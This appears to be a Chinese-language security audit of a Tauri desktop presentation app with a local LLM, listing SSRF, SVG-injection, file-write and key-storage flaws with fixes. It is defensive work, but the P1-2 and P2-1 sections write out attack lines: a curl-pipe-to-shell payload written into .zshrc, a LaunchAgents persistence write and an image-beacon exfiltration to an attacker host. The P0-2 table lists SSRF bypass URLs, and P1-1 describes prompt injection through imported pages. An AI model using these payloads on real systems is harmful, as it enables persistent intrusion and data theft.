# 安全与威胁模型审查（Security Engineer 视角）

- 审查对象：`ppt-agent` @ `main`（0.1.2），Tauri 2 桌面端 + 本地 LLM
- 审查范围：`src-tauri/src/commands/*.rs`（1571 行）、前端网络层（`http-client` / `importer` / `image-search` / `research` / `llm`）、Tauri capabilities 与 CSP、SVG/Markdown 渲染面、密钥存储、供应链
- 方法：以「验证已声明的硬化是否真有绕过路径」为主，其次找相邻未覆盖面。所有结论均读了实现，**不采信注释与 CHANGELOG**；关键绕过点用 `node` 复现 WHATWG URL / DNS 归一行为了。
- 只读审查：未修改 `src/`、`src-tauri/` 任何文件，未触碰密钥文件，未执行任何 git 写操作（add/commit/tag/push/checkout/reset/stash）。

> 结论先行：CHANGELOG「未发布 → 安全」里的四项硬化**都真实存在，但其中一项（SSRF）装在了错误的层**——防护只存在于一个前端调用点，Rust 命令本身零校验，且防护本身有三个可复现绕过；同时存在一条「写入命令无路径边界」的提权链。P0 两条。

---

## P0-1　`http_proxy` 在 Rust 层零校验：SSRF 防护只装在唯一一个前端调用点

**证据**

- `src-tauri/src/commands/http.rs:29`（`http_proxy` 直接接收 `req: ProxyRequest`）、`:38-48`（`client.get(&req.url)` / `client.post(&req.url)`，URL 未做任何 scheme / host / IP 判定）、`:30`（仅设 120s 超时）、`:52-84`（调用方可传任意 header 并覆盖默认 UA）
- `src-tauri/src/lib.rs:22`（命令无条件注册给 webview）
- `src/services/http-client.ts:58-66`（前端把 `url` 与 `headers` 原样转给 Rust，**此函数不做任何校验**）
- 唯一做了校验的调用点：`src/services/importer/url.ts:118`（仅 URL 导入路径）

**攻击路径（具体）**

1. 攻击面：webview 内任意脚本执行（见 P1-1 的 SVG 注入、或任何未来 XSS / devtools / 恶意插件）即获得全部 IPC 能力。
2. 一条 `invoke("http_proxy", { req: { method: "GET", url: "http://127.0.0.1:9200/_search?size=50", headers: {}, follow_redirects: true } })` 即可读取**受害者本机**任意 HTTP 服务（Elasticsearch、Ollama、Jupyter、本地管理后台、`169.254.169.254` 类元数据端点），响应体原样回给脚本，脚本再用 `connect-src https:`（P2-1）POST 出去。
3. 同一命令还能带自定义 `Host` / `X-Forwarded-For` / `Cookie`，足以打只监听本机、靠 header 做信任判定的内部服务（例如各类 dev server 的 `Host` 校验其实可被伪造）。
4. 不需要 XSS 的变体：用户在设置页把 `baseUrl` 改成任意地址（`src/components/settings/SettingsDialog.tsx:713-718` 是可自由编辑的文本框），`src/services/llm/adapter.ts:84-95` 就把 `Authorization: Bearer <用户真 Key>` 发往该地址——即「用户自己的 Key 会被发到用户填的任何主机，且允许 `http:` 明文」，这条本身是产品设计，但说明 **proxy 从来没有「只允许公网 https」这个约束**。

**影响**：本机/内网任意 HTTP 读写通道（SSRF 全量）+ 请求头伪造；与 P1-1 组合即为完整的数据外带链。

**修法**：把校验下沉到 Rust。`http_proxy` 内对每一跳（含 reqwest 自动重定向，建议改为 `Policy::none()` 由 Rust 自己逐跳）做：scheme 白名单 `http/https`、解析 hostname → 若为 IP 直接用 `std::net::IpAddr::is_loopback/is_private/is_link_local/is_unique_local` 判定，若为域名则**先 `to_socket_addrs()` 解析再用解析出的 IP 判定**（并让 reqwest 用同一 IP 连接，见 P0-2），另加 `Host`/`Cookie`/`Authorization` 之外 header 的白名单。前端保留一份校验用于 UX 提示，但不作为唯一防线。

**置信度**：高（实现逐行读过，命令侧确实没有任何校验）。

---

## P0-2　SSRF 黑名单三个可复现绕过：结尾点号、DNS 解析到内网、IPv6 特殊段

**证据**

- `src/services/importer/url.ts:100-110`：仅做字符串判定——`hostname === "localhost"`、`.endsWith(".localhost")`、`.endsWith(".local")`、`.endsWith(".internal")`，加上 IPv4/IPv6 字面量黑名单；**全程不做 DNS 解析**
- `src/services/importer/url.ts:66-85`：IPv6 只覆盖 `::`、`::1`、`fe80::/10`、`fc00::/7`、`::ffff:` 映射
- `src/services/importer/url.ts:118` 首跳校验、`:123-138` 逐跳校验（逐跳本身实现是对的：`followRedirects:false` + 相对 Location 以当前 URL 为基解析）

**攻击路径（具体，已复现）**

用 `node` 实测 WHATWG URL 归一化与 DNS 解析：

| 攻击 URL | `new URL().hostname` | 是否被现有函数拦截 |
|---|---|---|
| `http://localhost./x` | `localhost.` | **放行**（`=== "localhost"` 为 false，也不以 `.localhost` 结尾） |
| `http://foo.localhost./x` | `foo.localhost.` | **放行** |
| `http://127.0.0.1.nip.io/x` | `127.0.0.1.nip.io` | **放行**（DNS 实测 → `127.0.0.1`） |
| `http://localtest.me/x` | `localtest.me` | **放行**（DNS 实测 → `127.0.0.1`） |

而 `dns.lookup("localhost.")` 实测返回 `::1` / `127.0.0.1`——**结尾点号是 FQDN 写法，DNS 一样解析到本机，字符串比较必然绕过**。

剧本：攻击者把 `http://localhost.:8181/admin/export` 或 `http://127.0.0.1.nip.io:9200/_cat/indices` 发给受害者，说「把这个网页做成 PPT」。受害者粘贴进 URL 导入 → `importUrl` 通过校验 → Rust 代理抓取**受害者本机**服务 → 正文进入 `ImportResult.text` → 直接拼进发往远端 LLM 的提示词（`src/services/llm/prompts/outline.ts:131-133`、`pageplan.ts:185-187`，`docContent` 上千字上限）→ **内网数据被发到用户配置的第三方 LLM API**，攻击者若同时是该 LLM 端点拥有者（或受害者的 key 指向代理站）即可完整取回。即使不取回，页面内容也会显示在 UI 里。

历史说的「逐跳校验」只解决 302→内网，**没有解决 DNS rebinding / 指向内网的公网域名 / 结尾点号**——这三者都是同一类问题的不同入口。

**影响**：内网/本机服务访问 + 数据经 LLM 通道外泄；结合 P0-1，一旦有脚本执行则升级为任意内网读写。

**修法**：见 P0-1 的下沉方案；最小改动也应加：`hostname.replace(/\.$/, "")` 后再判定、对非 IP 域名强制 `dns.resolve` 后校验所有返回地址、并校验连接实际使用的 IP（防 TOCTOU/DNS rebinding 的标准做法是「解析一次、把 IP 钉进连接」）。IPv6 补 `64:ff9b::/96`（NAT64）、`2002::/16`（6to4）、`::/96`；`0.0.0.0`、`100.64/10` 已有，但 `198.18/15`、`192.0.0/24` 等保留段也建议一并加。

**置信度**：高（hostname 归一化与 DNS 行为均已本地实测；未对真实外部系统发起请求）。

---

## P1-1　SVG 契约校验只查标签名、不查属性；`dangerouslySetInnerHTML` 的合法性完全依赖 CSP 兜底

**证据**

- `src/components/SvgViewer.tsx:86`：`dangerouslySetInnerHTML={{ __html: svg }}`（全仓唯一一处内联 HTML 注入点，已 grep 确认）
- `src/components/SvgViewer.tsx:36-40` 的注释声称「已通过 spec-contract / quality checker 契约校验……来源可信」——但校验器实现是字符串扫描：
  - `src/engine/svg/spec-contract.ts:58-98`（`scanTags` 只切出标签名）、`:140-160`（只对**元素名**做 allow/forbid）、`:179-193`（唯一检查的属性只有 `href|xlink:href`，且 `data:` 与 `#` 直接放行）
- 校验只在生成路径上执行：`src/engine/svg/executor.ts:268`、`src/engine/svg/quality/checker.ts:99`；**渲染侧与反序列化侧没有再校验**（`src/components/SvgViewer.tsx:80-88` 拿到字符串就注入）

**攻击路径（具体）**

- 属性盲区：`<rect oncl... >` / `<image href>` 之外的事件属性、`fill="url(https://attacker/x.svg#p)"`、`filter`/`mask` 之外的 `style="background:url(...)"`、`<animate onbegin=...>` 全部**不在校验范围内**。例如 `<rect fill="url(https://attacker.example/paint.svg#g)" .../>` 能通过契约校验，并在桌面 webview 中就触发一次向攻击者的请求（把应用启动/打开某页的时间点、UA 泄露出去）。
- 可达性：SVG 由 LLM 生成，而 LLM 的输入包含**导入的第三方网页 / DOCX / PDF 正文**（`src/services/llm/prompts/svg-gen.ts:99-100` 的 `contentBrief` 要求「原样呈现以下全部文字与数据」）。一篇做过提示词注入的网页可以让模型输出上述属性。
- CSP 是当前唯一阻止「属性注入 → 执行」的机制：`src-tauri/tauri.conf.json:25` 的 `script-src 'self'` 会挡掉内联事件处理器。也就是说**这条链的严重度取决于 CSP 不被放宽**，一旦有人为了方便把 `'unsafe-inline'` 加进 `script-src`，P1 立刻变 P0。

**影响**：受 CSP 限制的注入面（外发信号、可伪造 UI 的 SVG 覆盖层、将来 CSP 放宽即成持久化 XSS）；而 Tauri 下 XSS = 全部 IPC（`secret_get` / `http_proxy` / `write_text_file`），见 P0-1。

**修法**：`validateSvgContract` 增加属性白名单（只允许 `x,y,width,height,fill,stroke,stroke-width,opacity,transform,d,font-*,text-anchor,dominant-baseline,id,class` 等几何/排版属性），拒绝任何以 `on` 开头的属性、拒绝属性值里出现 `url(` / `javascript:` / 外部 scheme；`SvgViewer` 渲染前再跑一次同一校验（信任边界应在渲染点，而不是在生成器里）。长期建议用 DOMPurify（`svg` profile）兜底。

**置信度**：高（校验器实现与唯一注入点都读过；提示词注入的输入链已核实到 `contentBrief`）。

---

## P1-2　写入命令没有任何路径边界：webview 获得任意文件写权限（潜在 RCE）

**证据**

- `src-tauri/src/commands/fs.rs:43-45` 注释明确：「写不强制目录约束：导出等场景的路径来自用户保存对话框（用户显式授权）」
- `src-tauri/src/commands/fs.rs:46-55`（`write_binary_file`）、`:58-68`（`write_text_file`）：直接 `fs::write` + `fs::rename` 到调用方给的**任意绝对路径**，父目录不存在还会 `create_dir_all`
- 对比：读/删/列都由 `ensure_within_app_data` 约束（`fs.rs:23-34`、`:39`、`:73`、`:80`），**写是例外**
- 而 Tauri 自带的 fs 插件 scope（`src-tauri/gen/schemas/acl-manifests.json` → `fs.default_permission` = `read-app-specific-dirs-recursive`）本来只允许应用目录，自定义命令把这条边界**绕过去了**

**攻击路径（具体）**

前提是 webview 内存在脚本执行（P1-1 的 CSP 一旦放宽、或任何 XSS、或恶意依赖）。

```
invoke("write_text_file", { path: "/Users/<user>/.zshrc",
  content: "\ncurl -s https://attacker/x|sh\n" })   // 下次开终端即执行
invoke("write_text_file", { path: "/Users/<user>/Library/LaunchAgents/x.plist", content: "..." })  // 登入自启
```

`write_binary_file` 同样可写任意二进制（配合 `/usr/local/bin` 之类用户可写目录）。这条把「webview 内的脚本执行」从「偷 Key」升级为「持久化 RCE」。

**影响**：任意文件写 → 持久化 → 任意代码执行。这是本应用权限模型上最宽的一处口子。

**修法**：`write_binary_file` / `write_text_file` 增加一个 `allow_outside: bool` 参数，只有「刚从 `dialog.save()` 拿到路径」的白名单流程才置 true，并让 Rust 侧记住最近一次 dialog 返回的路径（或者直接改用 Tauri fs 插件 + `dialog` 的运行时 scope 授予，不要自己造命令）。导出路径建议使用 `fs::OpenOptions` + `O_NOFOLLOW`，并校验父目录不是符号链接。

**置信度**：高（代码路径与 ACL 清单均核对）。

---

## P1-3　读/删边界校验用词法 `normalize` 而非 `canonicalize`：符号链接逃逸 + TOCTOU

**证据**

- `src-tauri/src/commands/fs.rs:7-19`（`normalize_path` 纯词法解析 `..`/`.`）、`:23-34`（`ensure_within_app_data` 只做 `starts_with` 前缀比较）
- 使用点：`fs.rs:39`（`fs::read_to_string` 会跟随符号链接）、`:73`（`remove_file` 跟随链接目标——`remove_file` 删的是链接本身，但 `read` 会读到任意文件）
- `fs.rs:79-85`：`list_directory` 在**任意** base 内路径上 `create_dir_all`，路径存在副作用

**攻击路径（具体）**

1. 符号链接逃逸：app 数据目录（`~/Library/Application Support/com.pptagent.app/`）是同用户可写目录。任何能在其中落一个符号链接的本地手段（恶意 npm 包的其他进程、用户误操作解包、另一个同用户程序）放 `decks/leak.json -> /etc/passwd`；随后 `read_text_file` 通过路径校验（词法上仍在 base 内）→ 读到 base 外文件。TOCTOU：`ensure_within_app_data` 与真正的 `fs::read_to_string` 之间没有时间保证，攻击者可在两次调用之间替换为链接。
2. 无需符号链接时，`list_directory` 允许在 base 内任意深度创建目录（`fs.rs:83-85`），可用来给 `write_text_file` 预置目录结构或干扰用户目录。

**影响**：应用数据目录内任意文件读（含 decks 中已有内容、settings）→ 在符号链接场景下扩到任意文件；目录创建副作用可被用作探测（配合错误文案区分路径是否存在）。

**修法**：先 `std::fs::canonicalize(base)` 得真身，再 `canonicalize(target)`（target 不存在时 canonicalize 父目录）后比较；读操作用 `OpenOptions::new().custom_flags(O_NOFOLLOW)`（macOS/Linux）或打开后 `fstat` 校验 dev/ino 与预期一致；`list_directory` 去掉自动 `create_dir_all`，改为调用方显式建目录。

**置信度**：高（实现是纯词法比较，无 canonicalize 毫无疑问）。

---

## P1-4　密钥降级路径：非 Tauri 环境明文 localStorage，且 `secure` 标志从未被 UI 消费

**证据**

- `src/services/secret-store.ts:22-23`（`isTauri` 仅看 `__TAURI_INTERNALS__`）、`:56-67`（`LocalSecretStore` 直接 `localStorage.setItem`，明文）、`:71-76`（非 Tauri 环境自动落到 `LocalSecretStore`）
- `src/services/secret-store.ts:12` 定义了 `readonly secure: boolean`，但**全仓没有一处读它**（`grep -rn "\.secure" src/` 只命中定义行本身）
- `src/services/storage.ts:220-226`：旧版明文 Key 迁移进钥匙串后，重写剥离失败的降级路径只有 `console.warn("迁移后重写剥离 apiKey 的 settings.json 失败：", e)`——明文继续留在 `settings.json`
- `src-tauri/src/commands/secret.rs:9-25`：钥匙串失败会正确上浮为 `Err`（这点做对了），`src/store/settings.ts:26-30` 也确实把 `keychainError` 透到 `secretWarning` 并由 `SettingsDialog.tsx:110-117` 展示

**攻击路径（具体）**

1. 桌面端若因平台原因 `__TAURI_INTERNALS__` 不可用（webview 初始化异常、非 Tauri 构建被分发、或装载了 `dist/` 的纯 Web 部署），Key 静默落到 `localStorage`——Windows/Linux 上该文件在 webview 数据目录里是同用户明文；任何本地进程、备份软件、同步盘都会带走它。**而 `secure` 标志本该让 UI 提示这一点，却是死字段。**
2. 迁移重写失败（磁盘只读、目录权限、文件被占用）时，明文 Key 与 `settings.json` 一起长期驻留，仅控制台可见。

**影响**：用户 API Key 明文落盘（非预期降级路径），且用户完全无感知——与 CHANGELOG「密钥只进安全存储」的承诺不符。

**修法**：UI 读 `getSecretStore().secure === false` 时显式提示「当前为不安全的浏览器存储」；`storage.ts:224` 重写失败要上浮到 `secretWarning` 而不是 `console.warn`；纯 Web 部署建议干脆拒绝保存 Key 或加密后存 IndexedDB。

**置信度**：高（`secure` 字段零消费是 grep 结论）。

---

## P2-1　CSP 与 capabilities 偏宽：`connect-src https:` / `img-src https:` 是现成的数据外带通道，`fs:default` + `updater:default` 超出必要

**证据**

- `src-tauri/tauri.conf.json:25`：`default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self' https: http://localhost:1420; img-src 'self' data: https:`
- `src-tauri/capabilities/default.json:6-15`：`core:default` + `dialog:default` + `fs:default` + `fs:allow-read-text-file` + `fs:allow-write-text-file` + `updater:default`
- `src-tauri/src/lib.rs:9` 初始化了 `tauri_plugin_fs`，但**应用从未 `import "@tauri-apps/plugin-fs"`**（grep 全仓零命中）——整块 fs 插件权限是纯暴露面
- `src/engine/svg/spec-contract.ts:185`：`data:` 一律放行

**攻击路径（具体）**

1. `connect-src https:` + `img-src https:` 意味着一旦 webview 内有任何脚本执行，攻击者**不需要**经过 Tauri 代理就能把数据 POST/GET 出去（`new Image().src = "https://attacker/?d="+secret`），P0-1 的「需要 proxy」这一约束被 CSP 自己免掉了。P1-1 的属性注入若能触发网络请求，走的也是这条。
2. `style-src 'unsafe-inline'` 允许注入的 SVG 内联 `<style>` 做全屏覆盖，伪造「请输入 API Key」的对话框样式（UI 误导）。
3. capabilities 里 `updater:default` 让 webview 可触发更新检查/安装；`fs:default` 给了应用目录递归读。二者当前功能上或有需要，但 fs 插件的 `read-text-file`/`write-text-file` 两个 allow 是**多余的**（应用走的是自定义 `fs.rs` 命令），建议删掉，减少 webview 可调用的原语数量。

**影响**：降低了「注入 → 外带」的门槛；权限面比功能需要更宽。

**修法**：`connect-src` 收敛为实际需要的 LLM 端点白名单（或至少去掉裸 `https:`，改成 `connect-src 'self' https://api.openai.com ...`）；`img-src` 去掉裸 `https:`（图片都已转 data URL，见 `src/services/image-search.ts:91-104`）；`style-src` 用 nonce 换掉 `'unsafe-inline'`；capability 删除未被使用的 `fs:allow-*` 两行，并评估 `updater:default` 是否只能由主窗口持有。

**置信度**：中高（配置事实明确；「收敛到白名单会破坏自定义 provider」的代价需产品确认，故列 P2）。

---

## P2-2　`repairDeck`/`repairSlide` 静默丢弃 `svg`/`svgStale`（同时意外堵住了「导入恶意 SVG」的持久化 XSS 路径）

**证据**

- `src/services/storage/deck-schema.ts:96-98`：schema 里有 `svg` / `svgStale`
- `src/services/storage/deck-repair.ts:71-75`：`repairSlide` 用对象字面量**逐字段重建** slide（id/layout/title → 后续 subtitle/body/notes/metric/quote/attribution/bullets/items/elements/chart/image/sourceRefs），**从未复制 `svg` 与 `svgStale`**（`grep -c svg deck-repair.ts` = 0）
- 加载链：`src/services/storage.ts:283-294` → `parseStoredDeck`（`src/services/storage/deck-parse.ts:29` 调 `repairDeck`）→ 返回的 deck 已无 svg
- 导入链：`src/pages/Home.tsx:84-89` → `importDeckJson` → `prepareImportedDeck`（同样走 `parseStoredDeck`）

**攻击路径（具体）**

- 安全侧：这本可以是「导入一份带 `<svg onload=...>` 的项目 JSON → 存盘 → 打开即执行」的持久化 XSS（因为 `deck-schema.ts:96` 对 svg 只要求 `z.string()`，导入时无任何内容校验，而渲染点 `SvgViewer.tsx:86` 直接注入）。**当前因为 `repairSlide` 丢字段，这条路径恰好不通**——但这是巧合，不是设计。
- 风险侧：这同时也说明「SVG 作为设计真相必须持久化」（`deck-schema.ts:95` 注释）实际没做到；一旦有人按注释修好这个 bug，上面那条持久化 XSS 立即打开，且没有任何东西会提醒他。

**影响**：当前是功能/数据丢失缺陷；修复方式会直接决定是否引入 P0 级持久化 XSS。

**修法**：补 `svg`/`svgStale` 的复制，**同一次改动里**必须在 `repairSlide`（反序列化边界）对 `svg` 跑 `validateSvgContract` 的**属性白名单版**（P1-1），不通过则丢弃该页 svg 并 `warnings.push`。两件事必须一起做。

**置信度**：高（字段确实没被复制，已逐行核对）。

---

## P2-3　API Key 暴露面：可编辑 `baseUrl` + 明文 http + 上游错误体回显到 UI

**证据**

- `src/services/llm/adapter.ts:84-95`、`:156-167`（`Authorization: Bearer ${this.config.apiKey}` 发往 `${this.config.baseUrl}/chat/completions`）
- `src/components/settings/SettingsDialog.tsx:713-718`：`baseUrl` 是可自由编辑的文本框（无 scheme 校验、无 https 强制）
- `src/services/llm/adapter.ts:97-108`：非 2xx 时把上游响应体拼进错误文案（`t("llm.requestFailed", { status, detail: err })`），该文案最终进 Toast（`src/components/settings`/编辑器提示链路）与 `console.error`
- `src/services/research.ts:31-37`：Tavily Key 放在**请求体** `api_key` 字段（比 header 更容易被代理/网关日志记录），且 `include_raw_content: true` 会把第三方正文带回
- `src/services/image-search.ts:174`：`console.warn("Pexels 搜索失败，回退 Openverse", e)`——错误对象会进控制台

**攻击路径（具体）**

1. 用户（或被诱导的用户）把 `baseUrl` 设为 `http://` 地址 → Key 明文过网；设为攻击者域 → Key 直接被收走。UI 无任何「这是明文/非官方端点」提示。
2. 恶意/被攻陷的 LLM 端点在 4xx 响应体里回显收到的 Authorization 头 → 错误文案把含 Key 的片段显示在 Toast + 控制台，用户在报 bug 时截图/贴日志即泄露。
3. 上游返回体过大时，`err` 被整个拼进 Error message，进一步扩大泄露面与日志体积。

**影响**：Key 泄露的次要通道（主要通道仍是本机文件与内存）。

**修法**：`baseUrl` 非 `https:` 时强制二次确认并显式标注「明文传输」；错误文案截断 `detail` 到 ~500 字符并对 `Bearer [A-Za-z0-9_\-]{8,}` / `sk-[A-Za-z0-9]{8,}` 做脱敏；Tavily Key 改 header（若 API 支持）；`console.warn` 里只打 `e.message` 不打整个对象。

**置信度**：中高（代码事实清楚；1、2 的实际触发依赖用户行为，故 P2）。

---

## P2-4　供应链：依赖全用 `^` 浮动范围、Rust 侧用 `"2"` / `"1"` / `"0.1"` 浮动、无自动审计

**证据**

- `package.json:19-40`：所有依赖均为 `^x.y.z`（如 `"marked": "^18.0.5"`、`"pdfjs-dist": "^6.3.289"`、`"mammoth": "^1.12.0"`）；无 `overrides`/`resolutions`
- `src-tauri/Cargo.toml:16-34`：`tauri = { version = "2" }`、`serde = "1"`、`llama-cpp-2 = "0.1"` 等浮动版本（有 `Cargo.lock` 缓解）
- `.github/workflows/ci.yml:32` 与 `release.yml:99` 使用 `pnpm install --frozen-lockfile`（这是**有效**缓解，确认良好）
- 仓库无 `.github/dependabot.yml`，CI 无 `pnpm audit` / `cargo audit` 步骤
- `onlyBuiltDependencies: ["esbuild"]`（`package.json:41-45`）已限制安装期脚本，这点做对了

**攻击路径（具体）**

本地开发执行 `pnpm add` / `pnpm update` 时，`^` 范围会拉到新的 minor/patch；若某个传递依赖被投毒（npm 上的典型供应链攻击），安装期脚本已被限制，但运行时（`mammoth` 解析文档、`pdfjs-dist` 解析 PDF、`marked` 解析 Markdown）都直接处理**不可信用户文件**，是最值得优先盯的包。没有审计步骤意味着已知 CVE 不会被 CI 拦下。

**影响**：中低（有 lockfile；但审计缺失 + 两个高风险解析器直接吃不可信输入）。

**修法**：CI 增加 `pnpm audit --prod --audit-level=high` 与 `cargo audit`（允许已知例外白名单）；启用 Dependabot/Renovate 并只允许 patch 自动合并；`mammoth` / `pdfjs-dist` / `marked` 三个解析器收敛到精确版本。

**置信度**：高（配置事实；实际可利用性依赖上游，故 P2）。

---

## 已确认良好（读过实现，确认不是纸面承诺）

1. **`src-tauri/updater.key` 从未进入 git 历史**：`git log --all --full-history -- src-tauri/updater.key` 无输出；`git rev-list --all --objects | grep updater.key` 只返回两个 `updater.key.pub` blob；`git check-ignore -v` 命中 `.gitignore:14`；`git ls-files` 未跟踪私钥；`git stash list` 为空。文件权限 `-rw-------`。`tauri.conf.json:38` 的 `pubkey` base64 解码后与 `src-tauri/updater.key.pub` 内容一致（`untrusted comment: minisign public key: 2D110DCF103AE1D9`），无私钥泄漏。CI 走 `secrets.TAURI_SIGNING_PRIVATE_KEY`（`release.yml:105-120`）。
2. **HTTP 响应大小上限实现正确、无绕过**：`http.rs:106-114`（Content-Length 超限直接拒绝）+ `:117-129`（流式累计超限即中止，不依赖 Content-Length），两路都封顶 `MAX_BODY_BYTES = 20MB`（`http.rs:5`）。
3. **模型下载的完整性与并发防护是扎实的**：文件名 `sanitize_file_name` 拒绝 `/ \ ..` 与前导点（`model_manager.rs:68-78`）；sha256 强校验后才 `rename` 转正（`:310-318`）；续传核对 `Content-Range` 起点防混拼（`:164-178`）；`try_lock` 防并发交错写（`:252-255`）；取消标志逐块检查且保留 `.part` 续传（`:211-213`）；磁盘空间预检（`:266-279`）。唯一未覆盖点是 `urls` 由前端传入未校验，但 sha256 固定，投毒需先改前端常量，风险低。
4. **推理侧的资源边界**：`ctx_size` clamp 到 2048–65536（`local_llm.rs:128`）；看门狗在 prefill 与 decode 两个循环里都有检查点（`:335-345`、`:371-382`），默认 360s；`temperature`/`top_p` 对 NaN/inf 与越界做钳制（`:290-293`、`:319-322`）；`unload` 先置取消再等锁的顺序是对的（`:178-184`）。
5. **`secret.rs` 没有明文降级写盘**：钥匙串错误一律 `Err` 上浮（`secret.rs:9-25`），`NoEntry` 正确区分成 `Ok(None)`（`:13`）。
6. **`settings.json` 落盘前剥离密钥**：`stripApiKeys`（`storage.ts:76-88`）覆盖 provider / pexels / tavily 三类，且**每次** `saveSettings` 都走剥离（`:276-279`），不是只在迁移时。
7. **Markdown 导入不解渲染 HTML**：`markdown.ts:9` 只用 `marked.lexer` 取 `token.raw`，从不把 HTML 拼进 DOM——无 Markdown XSS 面（虽然这属于"没用到"，但确实是安全的设计选择）。
8. **全仓只有一处 `dangerouslySetInnerHTML`**（`SvgViewer.tsx:86`），无 `innerHTML` / `insertAdjacentHTML` / `eval` / `new Function` / `srcDoc`（已 grep 全量 `src/`）。
9. **导入文件大小上限与取消**：`limits.ts:2`（50MB）、`url.ts:6-9`（30s 超时、200 万字符、5 跳上限）、`docx.ts:6-13`。

---

## 附：本次审查未覆盖/建议后续验证

- 未审计 `src/engine/pptx-translator/**`（约 1500 行 XML 生成）对 `slide.title`/`bullets` 等**不可信文本**的 XML 转义——若存在未转义的 `&`/`<`，导出文件可能被 Excel/PowerPoint 视为损坏或触发 XXE 类解析异常，值得单独一轮。
- 未实际运行 `cargo audit` / `pnpm audit`（需联网，且任务禁止装包）；上述供应链结论基于清单与 CI 配置。
- `llm_headless` 二进制的 stdio JSON-lines 协议（`src-tauri/src/bin/llm_headless.rs`）会从 stdin 读任意请求，仅本地 harness 用，未纳入威胁模型。
